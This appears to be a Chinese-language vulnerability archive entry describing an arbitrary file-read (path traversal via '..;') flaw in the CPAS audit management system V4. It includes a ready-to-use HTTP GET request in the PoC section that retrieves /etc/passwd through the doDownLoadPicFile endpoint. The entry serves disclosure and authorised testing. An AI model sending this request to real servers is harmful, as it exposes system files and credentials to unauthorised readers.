---
title: 友数聚科技-CPAS审计管理系统V4 /cpasm4/static/..;/mobileUploadPictureController/doDownLoadPicFile 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: CPAS审计管理系统
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Hw1_bwKHXOuZ-0k4Ee5_iRKI2UTvelaIs3jUJ6U7G3acIo4KFZ2435bJC1nbPFOLtWIiV6ciiXMX0njF7elR99Y_smDSsnoc8baQmFG5rpQsQ48I555md50Wld74bC-x0nQcyjTGBJ3neyoupzMvB5cbjTo0lEykdHV7nT-F-AkXUROmPwzkIzQeANJVUFgdPrUpqw
references:
- https://www.hacktwohub.com/4935.html
- https://stemcellsclinical.com/vulnerability?page=4
- https://www.gm7.org/archives/58036
- https://cn-sec.com/archives/3594975.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/144734176
---

# 友数聚科技-CPAS审计管理系统V4 /cpasm4/static/..;/mobileUploadPictureController/doDownLoadPicFile 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Hw1_bwKHXOuZ-0k4Ee5_iRKI2UTvelaIs3jUJ6U7G3acIo4KFZ2435bJC1nbPFOLtWIiV6ciiXMX0njF7elR99Y_smDSsnoc8baQmFG5rpQsQ48I555md50Wld74bC-x0nQcyjTGBJ3neyoupzMvB5cbjTo0lEykdHV7nT-F-AkXUROmPwzkIzQeANJVUFgdPrUpqw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：CPAS审计管理系统
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

友数聚科技-CPAS审计管理系统V4+是一款审计管理软件。其/mobileUploadPictureController/doDownLoadPicFile接口在处理picPath参数时，未对用户输入进行充分过滤，攻击者可以通过构造包含目录遍历序列（如..;）的路径参数，读取服务器上的任意文件。成功利用此漏洞可导致服务器敏感信息泄露，例如系统配置文件、数据库凭证等关键数据，从而可能为进一步攻击提供便利。

## PoC

```http
GET /cpasm4/static/..;/mobileUploadPictureController/doDownLoadPicFile?picPath=%2Fetc%2Fpasswd&fileType=1 HTTP/1.1
```

独立文件：[`pocs/2026/2026_友数聚科技-cpas审计管理系统v4-cpasm4-static-mobileuploadpicturecontroller-dodownloadpicfile-文件读取漏洞.http`](../../pocs/2026/2026_友数聚科技-cpas审计管理系统v4-cpasm4-static-mobileuploadpicturecontroller-dodownloadpicfile-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.hacktwohub.com/4935.html
- https://stemcellsclinical.com/vulnerability?page=4
- https://www.gm7.org/archives/58036
- https://cn-sec.com/archives/3594975.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/144734176
